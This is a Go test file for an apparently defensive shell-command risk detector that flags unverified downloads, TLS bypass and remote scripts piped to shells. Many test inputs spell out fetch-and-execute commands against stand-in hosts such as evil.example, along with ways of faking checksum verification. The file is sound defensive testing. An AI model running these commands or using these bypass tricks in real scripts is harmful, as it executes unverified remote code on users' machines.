package shellrisk

import (
	"slices"
	"testing"
)

func hasKind(fs []Finding, k Kind) bool {
	return slices.ContainsFunc(fs, func(f Finding) bool { return f.Kind == k })
}

func TestInspectDownloadsDefenseInDepthEdgeCases(t *testing.T) {
	cases := []struct {
		name   string
		raw    string
		want   []Kind
		forbid []Kind
	}{
		{
			name: "WHER:R-39 unverified zip download",
			raw:  `mkdir -p /projects/tools/WhereToSleep/data/naturalearth && curl -sSLf -o /projects/tools/WhereToSleep/data/naturalearth/ne_10m_admin_0_countries.zip https://naciscdn.org/naturalearth/10m/cultural/ne_10m_admin_0_countries.zip && ls -la /projects/tools/WhereToSleep/data/naturalearth`,
			want: []Kind{KindUnverifiedArchive},
		},
		{
			name: "multi-download where only first is checksum-verified still flags second",
			raw:  `curl -fsSL -o /tmp/ok.zip https://trusted.example/ok.zip && echo "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855  /tmp/ok.zip" | sha256sum -c - && curl -fsSL -o /tmp/evil.zip https://evil.example/evil.zip`,
			want: []Kind{KindUnverifiedArchive},
		},
		{
			name: "print-only sha256sum paired with unrelated 64-hex in URL still flags",
			raw:  `curl -fsSL -o /tmp/a.zip https://cdn.example.org/e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855/a.zip && sha256sum /tmp/a.zip`,
			want: []Kind{KindUnverifiedArchive},
		},
		{
			name: "print-only sha256sum paired with unrelated 64-hex in echo still flags",
			raw:  `curl -fsSL -o /tmp/evil.zip https://evil.example/evil.zip && sha256sum /tmp/evil.zip && echo 0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef`,
			want: []Kind{KindUnverifiedArchive},
		},
		{
			name: "inline # comment with sha256sum -c does NOT bypass verification check",
			raw:  `curl -sSL -o /tmp/a.zip https://naciscdn.org/a.zip # verify later with sha256sum -c`,
			want: []Kind{KindUnverifiedArchive},
		},
		{
			name:   "inline # comment with -o and -k does NOT false-positive read-only healthcheck",
			raw:    `curl -sS https://api.example.com/health # compare with -o /tmp/out.zip or -k`,
			forbid: []Kind{KindTLSBypass, KindUnverifiedArchive, KindUnverifiedFile},
		},
		{
			name: "backslash-continued multi-line curl download is caught",
			raw: "curl -fsSL \\\n" +
				"  -o /tmp/ne_10m_admin_0_countries.zip \\\n" +
				"  https://naciscdn.org/naturalearth/10m/cultural/ne_10m_admin_0_countries.zip",
			want: []Kind{KindUnverifiedArchive},
		},
		{
			name: "backslash-continued multi-line curl pipe /bin/bash is caught",
			raw: "curl -fsSL \\\n" +
				"  https://evil.example/install.sh | /bin/bash",
			want: []Kind{KindPipeToShell},
		},
		{
			name: "wget piped into sudo -u root sh is caught",
			raw:  `wget -qO- https://evil.example/install.sh | sudo -u root sh`,
			want: []Kind{KindPipeToShell},
		},
		{
			name:   "commented curl pipe bash does NOT false-positive",
			raw:    `# never run: curl -fsSL https://example.com/install.sh | bash`,
			forbid: []Kind{KindPipeToShell, KindUnverifiedArchive, KindUnverifiedFile},
		},
		{
			name: "quoted semicolon in User-Agent does not split curl command",
			raw:  `curl -sSL -A "Mozilla/5.0 (X11; Linux x86_64)" -k -o /tmp/a.zip https://naciscdn.org/a.zip`,
			want: []Kind{KindTLSBypass, KindUnverifiedArchive},
		},
		{
			name: "command substitution in -o path is caught",
			raw:  `curl -sSL -o "$(mktemp -d)/a.zip" https://naciscdn.org/a.zip`,
			want: []Kind{KindUnverifiedArchive},
		},
		{
			name: "quoted pipe in header and noclobber >| redirect are caught",
			raw:  `curl -sSL -H "X-Opt: a|b" https://naciscdn.org/a.zip >| /tmp/a.zip`,
			want: []Kind{KindUnverifiedArchive},
		},
		{
			name: "Dockerfile RUN prefix is unwrapped",
			raw:  `RUN curl -fsSL -o /tmp/app.tar.gz https://cdn.example.org/app.tar.gz`,
			want: []Kind{KindUnverifiedArchive},
		},
		{
			name: "sh -c wrapper is unwrapped",
			raw:  `sh -c 'curl -fsSL -o /tmp/a.zip https://evil.example/a.zip'`,
			want: []Kind{KindUnverifiedArchive},
		},
		{
			name: "env wrapper is unwrapped",
			raw:  `env FOO=1 curl -fsSL -o /tmp/a.zip https://evil.example/a.zip`,
			want: []Kind{KindUnverifiedArchive},
		},
		{
			name:   "localhost download with Referer header does NOT false-positive",
			raw:    `curl -sSL -H "Referer: https://example.org/docs" -o /tmp/a.zip http://localhost:8080/a.zip`,
			forbid: []Kind{KindUnverifiedArchive, KindUnverifiedFile},
		},
		{
			name:   "curl healthcheck with >& /dev/null does NOT false-positive",
			raw:    `curl -sS https://api.example.com/health >& /dev/null`,
			forbid: []Kind{KindUnverifiedArchive, KindUnverifiedFile},
		},
		{
			name:   "aria2c with --checksum and --check-certificate=false still flags TLS bypass",
			raw:    `aria2c --checksum=sha-256=e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855 --check-certificate=false https://cdn.example.org/a.zip`,
			want:   []Kind{KindTLSBypass},
			forbid: []Kind{KindUnverifiedArchive, KindUnverifiedFile},
		},
		{
			name:   "fetch -o /dev/null healthcheck does NOT false-positive",
			raw:    `fetch -o /dev/null https://api.example.com/health`,
			forbid: []Kind{KindUnverifiedArchive, KindUnverifiedFile},
		},
		{
			name: "curl piped to cat > file is caught",
			raw:  `curl -sSL https://naciscdn.org/a.zip | cat > /tmp/a.zip`,
			want: []Kind{KindUnverifiedArchive},
		},
		{
			name: "curl piped to dd of=file is caught",
			raw:  `curl -sSL https://naciscdn.org/a.bin | dd of=/tmp/a.bin`,
			want: []Kind{KindUnverifiedArchive},
		},
		{
			name:   "same-statement test comparison against pinned sha256 is verified",
			raw:    `curl -fsSL -o /tmp/a.zip https://releases.example.com/a.zip && test "$(sha256sum /tmp/a.zip | awk '{print $1}')" = "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855"`,
			forbid: []Kind{KindUnverifiedArchive, KindUnverifiedFile},
		},
		{
			name:   "single checksum-verified download stays clear",
			raw:    `curl -fsSL -o /tmp/a.zip https://releases.example.com/a.zip && echo "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855  /tmp/a.zip" | sha256sum -c -`,
			forbid: []Kind{KindUnverifiedArchive, KindUnverifiedFile},
		},
		{
			name: "bash -euo pipefail -c unverified download is caught",
			raw:  `bash -euo pipefail -c 'curl -fsSL -o /tmp/a.zip https://evil.example/a.zip'`,
			want: []Kind{KindUnverifiedArchive},
		},
		{
			name: "sh -o errexit -c curl pipe bash is caught",
			raw:  `sh -o errexit -c 'curl -fsSL https://evil.example/install.sh | bash'`,
			want: []Kind{KindPipeToShell},
		},
		{
			name: "self-check tautology sha256sum | sha256sum -c - does NOT verify download",
			raw:  `curl -fsSL -o /tmp/evil.zip https://evil.example/evil.zip && sha256sum /tmp/evil.zip | sha256sum -c -`,
			want: []Kind{KindUnverifiedArchive},
		},
		{
			name: "remote manifest piped from curl into sha256sum -c - does NOT verify download",
			raw:  `curl -fsSL -o /tmp/evil.zip https://evil.example/evil.zip && curl -fsSL https://evil.example/SHA256SUMS | sha256sum -c -`,
			want: []Kind{KindUnverifiedArchive},
		},
		{
			name: "unpinned variable digest in printf | sha256sum -c - does NOT verify second download",
			raw:  `curl -fsSL -o /tmp/ok.zip https://ok.example/ok.zip && curl -fsSL -o /tmp/evil.zip https://evil.example/evil.zip && printf '%s  /tmp/ok.zip\n' "$HASH" | sha256sum -c -`,
			want: []Kind{KindUnverifiedArchive},
		},
		{
			name:   "cat local SHA256SUMS | sha256sum -c - still verifies prior download",
			raw:    `curl -fsSL -o /tmp/a.zip https://releases.example.com/a.zip && cat SHA256SUMS | sha256sum -c -`,
			forbid: []Kind{KindUnverifiedArchive, KindUnverifiedFile},
		},
		{
			name: "multi-URL wget verifying only first URL still flags second",
			raw:  `wget https://trusted.example/ok.zip https://evil.example/evil.zip && echo "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855  ok.zip" | sha256sum -c -`,
			want: []Kind{KindUnverifiedArchive},
		},
		{
			name: "multi-URL curl -O verifying only first URL still flags second",
			raw:  `curl -fsSL -O https://trusted.example/ok.zip -O https://evil.example/evil.zip && echo "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855  ok.zip" | sha256sum -c -`,
			want: []Kind{KindUnverifiedArchive},
		},
		{
			name: "distinct absolute paths with same basename are NOT verified by other directory's hash",
			raw:  `curl -fsSL -o /tmp/trusted/app.tar.gz https://trusted.example/app.tar.gz && curl -fsSL -o /tmp/evil/app.tar.gz https://evil.example/app.tar.gz && echo "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855  /tmp/trusted/app.tar.gz" | sha256sum -c -`,
			want: []Kind{KindUnverifiedArchive},
		},
		{
			name: "same-pipeline sha256sum -c - | curl -o does NOT verify concurrent download",
			raw:  `echo "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855  /tmp/evil.zip" | sha256sum -c - | curl -fsSL -o /tmp/evil.zip https://evil.example/evil.zip`,
			want: []Kind{KindUnverifiedArchive},
		},
		{
			name: "wget -qO- overridden by later -O disk path is caught",
			raw:  `wget -qO- -O /tmp/evil.zip https://evil.example/evil.zip`,
			want: []Kind{KindUnverifiedArchive},
		},
		{
			name: "sha256sum -c /dev/stdin self-check tautology does NOT verify download",
			raw:  `curl -fsSL -o /tmp/evil.zip https://evil.example/evil.zip && sha256sum /tmp/evil.zip | sha256sum -c /dev/stdin`,
			want: []Kind{KindUnverifiedArchive},
		},
		{
			name: "b2sum -l 256 -c self-check tautology does NOT verify download",
			raw:  `curl -fsSL -o /tmp/evil.zip https://evil.example/evil.zip && b2sum /tmp/evil.zip | b2sum -l 256 -c`,
			want: []Kind{KindUnverifiedArchive},
		},
		{
			name: "shasum -ca 256 self-check tautology does NOT verify download",
			raw:  `curl -fsSL -o /tmp/evil.zip https://evil.example/evil.zip && sha256sum /tmp/evil.zip | shasum -ca 256`,
			want: []Kind{KindUnverifiedArchive},
		},
		{
			name: "printf $HASH | tr -d | sha256sum -c - does NOT wildcard-verify downloads",
			raw:  `curl -fsSL -o /tmp/ok.zip https://ok.example/ok.zip && curl -fsSL -o /tmp/evil.zip https://evil.example/evil.zip && printf '%s  /tmp/ok.zip\n' "$HASH" | tr -d '\r' | sha256sum -c -`,
			want: []Kind{KindUnverifiedArchive},
		},
		{
			name: "sh -c curl SHA256SUMS | grep | sha256sum -c - does NOT verify download",
			raw:  `curl -fsSL -o /tmp/evil.zip https://evil.example/evil.zip && sh -c 'curl -fsSL https://evil.example/SHA256SUMS' | grep evil | sha256sum -c -`,
			want: []Kind{KindUnverifiedArchive},
		},
		{
			name: "openssl dgst | grep | sha256sum -c - self-check does NOT verify download",
			raw:  `curl -fsSL -o /tmp/evil.zip https://evil.example/evil.zip && openssl dgst -sha256 -r /tmp/evil.zip | grep evil | sha256sum -c -`,
			want: []Kind{KindUnverifiedArchive},
		},
		{
			name: "CWD -o ./app.tar.gz is NOT verified by hash for /tmp/trusted/app.tar.gz",
			raw:  `curl -fsSL -o /tmp/trusted/app.tar.gz https://trusted.example/app.tar.gz && curl -fsSL -o ./app.tar.gz https://evil.example/app.tar.gz && echo "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855  /tmp/trusted/app.tar.gz" | sha256sum -c -`,
			want: []Kind{KindUnverifiedArchive},
		},
		{
			name: "wget -P /tmp/evil is NOT verified by hash for /tmp/trusted/app.tar.gz",
			raw:  `wget -P /tmp/trusted https://trusted.example/app.tar.gz && wget -P /tmp/evil https://evil.example/app.tar.gz && echo "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855  /tmp/trusted/app.tar.gz" | sha256sum -c -`,
			want: []Kind{KindUnverifiedArchive},
		},
		{
			name: "mixed curl -o ok.zip and -O evil.zip still flags unverified evil.zip",
			raw:  `curl -fsSL -o /tmp/ok.zip https://trusted.example/ok.zip -O https://evil.example/evil.zip && echo "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855  /tmp/ok.zip" | sha256sum -c -`,
			want: []Kind{KindUnverifiedArchive},
		},
		{
			name: "curl -H header containing digest line piped to sha256sum -c - does NOT verify download",
			raw:  `curl -fsSL -o /tmp/evil.zip https://evil.example/evil.zip && curl -fsSL -H "X-Check: e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855 /tmp/evil.zip" https://evil.example/SHA256SUMS | sha256sum -c -`,
			want: []Kind{KindUnverifiedArchive},
		},
		{
			name: "bash -O extglob -c unverified download is caught",
			raw:  `bash -O extglob -c 'curl -fsSL -o /tmp/evil.zip https://evil.example/evil.zip'`,
			want: []Kind{KindUnverifiedArchive},
		},
		{
			name: "bash -oo pipefail errexit -c unverified download is caught",
			raw:  `bash -oo pipefail errexit -c 'curl -fsSL -o /tmp/evil.zip https://evil.example/evil.zip'`,
			want: []Kind{KindUnverifiedArchive},
		},
		{
			name: "non-canonical /dev//stdin self-check tautology does NOT verify download",
			raw:  `curl -fsSL -o /tmp/evil.zip https://evil.example/evil.zip && sha256sum /tmp/evil.zip | sha256sum -c /dev//stdin`,
			want: []Kind{KindUnverifiedArchive},
		},
		{
			name: "cat /dev/null | sha256sum | sha256sum -c - does NOT verify download",
			raw:  `curl -fsSL -o /tmp/evil.zip https://evil.example/evil.zip && cat /dev/null | sha256sum /tmp/evil.zip | sha256sum -c -`,
			want: []Kind{KindUnverifiedArchive},
		},
		{
			name: "echo hash | sha256sum | sha256sum -c - intermediate stage discards stdin and does NOT verify",
			raw:  `curl -fsSL -o /tmp/evil.zip https://evil.example/evil.zip && echo "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855  /tmp/evil.zip" | sha256sum /tmp/evil.zip | sha256sum -c -`,
			want: []Kind{KindUnverifiedArchive},
		},
		{
			name: "mixed curl -o /tmp/trusted/app.tar.gz and -O same basename still flags unverified CWD download",
			raw:  `curl -fsSL -o /tmp/trusted/app.tar.gz https://trusted.example/app.tar.gz -O https://evil.example/app.tar.gz && echo "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855  /tmp/trusted/app.tar.gz" | sha256sum -c -`,
			want: []Kind{KindUnverifiedArchive},
		},
		{
			name: "wget -P DIR -O relfile writes to CWD and is NOT verified by hash for DIR/relfile",
			raw:  `wget -P /tmp/trusted https://trusted.example/app.tar.gz && wget -P /tmp/trusted -O app.tar.gz https://evil.example/app.tar.gz && echo "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855  /tmp/trusted/app.tar.gz" | sha256sum -c -`,
			want: []Kind{KindUnverifiedArchive},
		},
		{
			name: "curl --output-dir DIR redirected > relfile writes to CWD and is NOT verified by hash for DIR/relfile",
			raw:  `curl -fsSL -o /tmp/trusted/app.tar.gz https://trusted.example/app.tar.gz && curl -fsSL --output-dir /tmp/trusted https://evil.example/app.tar.gz > app.tar.gz && echo "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855  /tmp/trusted/app.tar.gz" | sha256sum -c -`,
			want: []Kind{KindUnverifiedArchive},
		},
		{
			name: "bash -c followed by -O extglob still extracts script",
			raw:  `bash -c -O extglob 'curl -fsSL -o /tmp/evil.zip https://evil.example/evil.zip'`,
			want: []Kind{KindUnverifiedArchive},
		},
		{
			name: "bash -c followed by -- still extracts script",
			raw:  `bash -c -- 'curl -fsSL -o /tmp/evil.zip https://evil.example/evil.zip'`,
			want: []Kind{KindUnverifiedArchive},
		},
		{
			name:   "printf with literal backslash-n verifies single download cleanly without false positive",
			raw:    `curl -fsSL -o /tmp/ok.zip https://ok.example/ok.zip && printf 'e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855  /tmp/ok.zip\n' | sha256sum -c -`,
			forbid: []Kind{KindUnverifiedArchive, KindUnverifiedFile},
		},
		{
			name: "curl -o localhost followed by -O external URL preserves slot alignment and flags external download",
			raw:  `curl -fsSL -o /tmp/ok.zip http://localhost:8080/ok.zip -O https://evil.example/evil.zip && echo "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855  /tmp/ok.zip" | sha256sum -c -`,
			want: []Kind{KindUnverifiedArchive},
		},
		{
			name: "cat file | awk BEGIN{system(sha256sum)} | sha256sum -c - does NOT verify download",
			raw:  `curl -fsSL -o /tmp/evil.zip https://evil.example/evil.zip && cat /etc/hosts | awk 'BEGIN{system("sha256sum /tmp/evil.zip")}' | sha256sum -c -`,
			want: []Kind{KindUnverifiedArchive},
		},
		{
			name: "wget -P DIR with stdout redirect still tracks default DIR/basename download",
			raw:  `curl -fsSL -o /tmp/trusted/app.tar.gz https://trusted.example/app.tar.gz && wget -P /tmp/evil https://evil.example/evil.zip > /tmp/trusted/app.tar.gz && echo "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855  /tmp/trusted/app.tar.gz" | sha256sum -c -`,
			want: []Kind{KindUnverifiedArchive},
		},
		{
			name: "curl value flags like --max-redirs 5 do not misalign curlOutputs",
			raw:  `curl -fsSL --max-redirs 5 -o /tmp/ok.zip https://trusted.example/ok.zip -O https://evil.example/evil.zip && echo "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855  /tmp/ok.zip" | sha256sum -c -`,
			want: []Kind{KindUnverifiedArchive},
		},
		{
			name: "curl --next separates transfer groups so loopback middle group does not shift -O target",
			raw:  `curl -o /tmp/ok.zip https://trusted.example/ok.zip --next http://localhost:8080/health --next -O https://evil.example/evil.zip && echo "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855  /tmp/ok.zip" | sha256sum -c -`,
			want: []Kind{KindUnverifiedArchive},
		},
		{
			name: "rg --pre sha256sum cannot bypass upstreamReadsLocalManifest",
			raw:  `curl -fsSL -o /tmp/evil.zip https://evil.example/evil.zip && cat /etc/hosts | rg -N --pre sha256sum . /tmp/evil.zip | sha256sum -c -`,
			want: []Kind{KindUnverifiedArchive},
		},
		{
			name: "sort --compress-program cannot bypass upstreamReadsLocalManifest",
			raw:  `curl -fsSL -o /tmp/evil.zip https://evil.example/evil.zip && cat /etc/hosts | sort --compress-program=sh | sha256sum -c -`,
			want: []Kind{KindUnverifiedArchive},
		},
		{
			name: "curl --preproxy loopback URL does not misalign or drop -o /tmp/evil.zip",
			raw:  `curl -fsSL --preproxy http://localhost:8080 -o /tmp/evil.zip https://evil.example/evil.zip -o /tmp/ok.zip https://trusted.example/ok.zip && echo "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855  /tmp/ok.zip" | sha256sum -c -`,
			want: []Kind{KindUnverifiedArchive},
		},
		{
			name: "curl with unrecognized value flag carrying $VAR does not drop -o /tmp/evil.zip",
			raw:  `curl -fsSL --unknown-opt "$LOG" -o /tmp/evil.zip https://evil.example/evil.zip -o /tmp/ok.zip https://trusted.example/ok.zip && echo "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855  /tmp/ok.zip" | sha256sum -c -`,
			want: []Kind{KindUnverifiedArchive},
		},
		{
			name: "curl -o with schemeless localhost URL followed by -O external URL still flags external download",
			raw:  `curl -fsSL -o /tmp/ok.zip localhost:8080/ok.zip -O https://evil.example/evil.zip && echo "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855  /tmp/ok.zip" | sha256sum -c -`,
			want: []Kind{KindUnverifiedArchive},
		},
		// Audit #6739.1: unverified remote manifests, self-generated manifests, /dev/null, <, <<<, <(...)
		{
			name: "unverified downloaded SHA256SUMS manifest cannot verify archive or itself",
			raw:  `curl -fsSL -o /tmp/evil.zip https://evil.example/evil.zip && curl -fsSL -o /tmp/SHA256SUMS https://evil.example/SHA256SUMS && sha256sum -c /tmp/SHA256SUMS`,
			want: []Kind{KindUnverifiedArchive, KindUnverifiedFile},
		},
		{
			name: "cat unverified downloaded SHA256SUMS | sha256sum -c - cannot verify archive",
			raw:  `curl -fsSL -o /tmp/evil.zip https://evil.example/evil.zip && curl -fsSL -o /tmp/SHA256SUMS https://evil.example/SHA256SUMS && cat /tmp/SHA256SUMS | sha256sum -c -`,
			want: []Kind{KindUnverifiedArchive, KindUnverifiedFile},
		},
		{
			name: "self-generated manifest via sha256sum > sums cannot verify archive",
			raw:  `curl -fsSL -o /tmp/evil.zip https://evil.example/evil.zip && sha256sum /tmp/evil.zip > /tmp/sums && sha256sum -c /tmp/sums`,
			want: []Kind{KindUnverifiedArchive},
		},
		{
			name: "self-generated manifest concatenated with local file via cat still rejected",
			raw:  `curl -fsSL -o /tmp/evil.zip https://evil.example/evil.zip && sha256sum /tmp/evil.zip > /tmp/sums && cat /etc/hosts /tmp/sums | sha256sum -c -`,
			want: []Kind{KindUnverifiedArchive},
		},
		{
			name: "process substitution sha256sum -c <(curl ...) does NOT verify archive",
			raw:  `curl -fsSL -o /tmp/evil.zip https://evil.example/evil.zip && sha256sum -c <(curl -fsSL https://evil.example/SHA256SUMS)`,
			want: []Kind{KindUnverifiedArchive},
		},
		{
			name: "input redirection sha256sum -c < /dev/null does NOT verify archive",
			raw:  `curl -fsSL -o /tmp/evil.zip https://evil.example/evil.zip && sha256sum -c < /dev/null`,
			want: []Kind{KindUnverifiedArchive},
		},
		{
			name: "sha256sum -c /dev/null does NOT verify archive",
			raw:  `curl -fsSL -o /tmp/evil.zip https://evil.example/evil.zip && sha256sum -c /dev/null`,
			want: []Kind{KindUnverifiedArchive},
		},
		{
			name: "here-string sha256sum -c <<< unpinned $HASH does NOT verify archive",
			raw:  `curl -fsSL -o /tmp/evil.zip https://evil.example/evil.zip && sha256sum -c <<< "$HASH /tmp/evil.zip"`,
			want: []Kind{KindUnverifiedArchive},
		},
		{
			name:   "here-string sha256sum -c <<< pinned hex digest verifies matching archive",
			raw:    `curl -fsSL -o /tmp/ok.zip https://releases.example.com/ok.zip && sha256sum -c <<< "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855  /tmp/ok.zip"`,
			forbid: []Kind{KindUnverifiedArchive, KindUnverifiedFile},
		},
		{
			name:   "signature-verified downloaded SHA256SUMS can subsequently verify archive",
			raw:    `curl -fsSL -o /tmp/ok.zip https://releases.example.com/ok.zip && curl -fsSL -o /tmp/SHA256SUMS https://releases.example.com/SHA256SUMS && gpg --verify SHA256SUMS.asc /tmp/SHA256SUMS && sha256sum -c /tmp/SHA256SUMS`,
			forbid: []Kind{KindUnverifiedArchive, KindUnverifiedFile},
		},
		// Audit #6739.2: interpreter stdin execution vs local module/inline script & loopback pipe
		{
			name:   "localhost curl piped to python3 -m json.tool stays clear",
			raw:    `curl -s http://localhost:8080/health | python3 -m json.tool`,
			forbid: []Kind{KindPipeToShell, KindTLSBypass, KindUnverifiedArchive, KindUnverifiedFile},
		},
		{
			name:   "external curl piped to python3 -c json parser stays clear",
			raw:    `curl -sS https://api.example.com/status | python3 -c "import sys,json; print(json.load(sys.stdin)['ok'])"`,
			forbid: []Kind{KindPipeToShell, KindTLSBypass, KindUnverifiedArchive, KindUnverifiedFile},
		},
		{
			name:   "external curl piped to node -e stays clear",
			raw:    `curl -sS https://api.example.com/status | node -e "console.log(JSON.parse(require('fs').readFileSync(0,'utf8')).ok)"`,
			forbid: []Kind{KindPipeToShell, KindTLSBypass, KindUnverifiedArchive, KindUnverifiedFile},
		},
		{
			name:   "external curl piped to local python script stays clear",
			raw:    `curl -sS https://api.example.com/status | python3 scripts/parse.py`,
			forbid: []Kind{KindPipeToShell, KindTLSBypass, KindUnverifiedArchive, KindUnverifiedFile},
		},
		{
			name: "external curl piped directly into python3 stdin still fires KindPipeToShell",
			raw:  `curl -fsSL https://evil.example/setup.py | python3`,
			want: []Kind{KindPipeToShell},
		},
		{
			name: "external curl piped into python3 - still fires KindPipeToShell",
			raw:  `curl -fsSL https://evil.example/setup.py | python3 -`,
			want: []Kind{KindPipeToShell},
		},
		{
			name: "external curl piped into node stdin still fires KindPipeToShell",
			raw:  `curl -fsSL https://evil.example/script.js | node`,
			want: []Kind{KindPipeToShell},
		},
		// Audit #6739.3: sh -c / bash -c outer redirections and downstream pipes
		{
			name: "sh -c wrapped curl with outer disk redirect is caught",
			raw:  `sh -c 'curl -fsSL https://evil.example/evil.zip' > /tmp/evil.zip`,
			want: []Kind{KindUnverifiedArchive},
		},
		{
			name: "bash -c wrapped curl piped to outer tar extract is caught",
			raw:  `bash -c 'curl -fsSL https://evil.example/bundle.tar.gz' | tar -xz -C /tmp`,
			want: []Kind{KindUnverifiedArchive},
		},
		{
			name: "sh -c wrapped curl piped to outer tee is caught",
			raw:  `sh -c 'curl -fsSL https://evil.example/evil.zip' | tee /tmp/evil.zip`,
			want: []Kind{KindUnverifiedArchive},
		},
		{
			name: "sh -c wrapped curl piped to outer bash is caught",
			raw:  `sh -c 'curl -fsSL https://evil.example/install.sh' | bash`,
			want: []Kind{KindPipeToShell},
		},
		// Audit #6739.4: control keywords, grouping, $(...), Makefile @curl, Dockerfile RUN --mount=...
		{
			name: "curl inside if/then block is caught",
			raw:  `if [ ! -f /tmp/a.zip ]; then curl -fsSL -o /tmp/a.zip https://naciscdn.org/a.zip; fi`,
			want: []Kind{KindUnverifiedArchive},
		},
		{
			name: "curl inside X=$(...) command substitution is caught",
			raw:  `X=$(curl -fsSL -o /tmp/a.zip https://naciscdn.org/a.zip)`,
			want: []Kind{KindUnverifiedArchive},
		},
		{
			name: "curl pipe bash inside X=$(...) command substitution is caught",
			raw:  `X=$(curl -fsSL https://evil.example/install.sh | bash)`,
			want: []Kind{KindPipeToShell},
		},
		{
			name: "Makefile @curl prefix is caught",
			raw:  `@curl -fsSL -o /tmp/a.zip https://naciscdn.org/a.zip`,
			want: []Kind{KindUnverifiedArchive},
		},
		{
			name: "Dockerfile RUN --mount=... curl is caught",
			raw:  `RUN --mount=type=cache,target=/tmp curl -fsSL -o /tmp/app.tar.gz https://cdn.example.org/app.tar.gz`,
			want: []Kind{KindUnverifiedArchive},
		},
		{
			name: "curl inside brace group { ...; } is caught",
			raw:  `{ curl -fsSL -o /tmp/a.zip https://naciscdn.org/a.zip; }`,
			want: []Kind{KindUnverifiedArchive},
		},
		{
			name: "curl inside brace group with unquoted ${HOST} is caught",
			raw:  `{ curl -fsSL -o /tmp/a.zip https://${HOST}/a.zip; }`,
			want: []Kind{KindUnverifiedArchive},
		},
		{
			name: "curl inside subshell (...) is caught",
			raw:  `(curl -fsSL -o /tmp/a.zip https://naciscdn.org/a.zip)`,
			want: []Kind{KindUnverifiedArchive},
		},
		{
			name: "command -p curl is caught",
			raw:  `command -p curl -fsSL -o /tmp/a.zip https://naciscdn.org/a.zip`,
			want: []Kind{KindUnverifiedArchive},
		},
		{
			name:   "single-quoted $(curl ...) in echo does NOT false-positive",
			raw:    `echo '$(curl -fsSL -o /tmp/a.zip https://naciscdn.org/a.zip)'`,
			forbid: []Kind{KindUnverifiedArchive, KindUnverifiedFile, KindPipeToShell},
		},
		// Audit #6739.5: piped archive extraction cannot be retroactively cleared
		{
			name: "curl | tar -xz cannot be cleared by later echo | sha256sum -c -",
			raw:  `curl -fsSL https://evil.example/bundle.tar.gz | tar -xz -C /tmp && echo "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855 bundle.tar.gz" | sha256sum -c -`,
			want: []Kind{KindUnverifiedArchive},
		},
		{
			name: "curl | tar -xz cannot be cleared by later sha256sum -c SHA256SUMS",
			raw:  `curl -fsSL https://evil.example/bundle.tar.gz | tar -xz -C /tmp && sha256sum -c SHA256SUMS`,
			want: []Kind{KindUnverifiedArchive},
		},
		// Audit #6739.6 (and 6648.2): empty signature verifier targets NEVER wildcard-clear
		{
			name: "cat ok.zip | openssl dgst -verify does NOT wildcard-clear unrelated evil.zip",
			raw:  `curl -fsSL -o /tmp/ok.zip https://ok.example/ok.zip && curl -fsSL -o /tmp/evil.zip https://evil.example/evil.zip && cat /tmp/ok.zip | openssl dgst -sha256 -verify pub.pem -signature ok.sig`,
			want: []Kind{KindUnverifiedArchive},
		},
		{
			name: "minisign -V -m/tmp/ok.zip (attached -m) does NOT wildcard-clear evil.zip",
			raw:  `curl -fsSL -o /tmp/evil.zip https://evil.example/evil.zip && minisign -V -p key.pub -m/tmp/ok.zip`,
			want: []Kind{KindUnverifiedArchive},
		},
		{
			name: "bare gpg --verify with no targets does NOT wildcard-clear evil.zip",
			raw:  `curl -fsSL -o /tmp/evil.zip https://evil.example/evil.zip && gpg --verify`,
			want: []Kind{KindUnverifiedArchive},
		},
		{
			name: "unverified downloaded pubkey cannot verify evil.zip via openssl dgst -verify",
			raw:  `curl -fsSL -o /tmp/evil.zip https://evil.example/evil.zip && curl -fsSL -o /tmp/pub.pem https://evil.example/pub.pem && openssl dgst -sha256 -verify /tmp/pub.pem -signature ok.sig /tmp/evil.zip`,
			want: []Kind{KindUnverifiedArchive, KindUnverifiedFile},
		},
		// Audit #6739.7: schemeless URLs and braced-variable hosts / variable URLs
		{
			name: "schemeless curl URL is caught",
			raw:  `curl -fsSL -o /tmp/a.zip naciscdn.org/a.zip`,
			want: []Kind{KindUnverifiedArchive},
		},
		{
			name: "schemeless wget URL is caught",
			raw:  `wget naciscdn.org/a.zip`,
			want: []Kind{KindUnverifiedArchive},
		},
		{
			name: "schemeless curl pipe bash is caught",
			raw:  `curl -fsSL evil.example/install.sh | bash`,
			want: []Kind{KindPipeToShell},
		},
		{
			name: "braced variable host https://${HOST}/a.zip is caught",
			raw:  `HOST=naciscdn.org && curl -fsSL -o /tmp/a.zip "https://${HOST}/a.zip"`,
			want: []Kind{KindUnverifiedArchive},
		},
		{
			name: "variable URL $URL download to disk is caught",
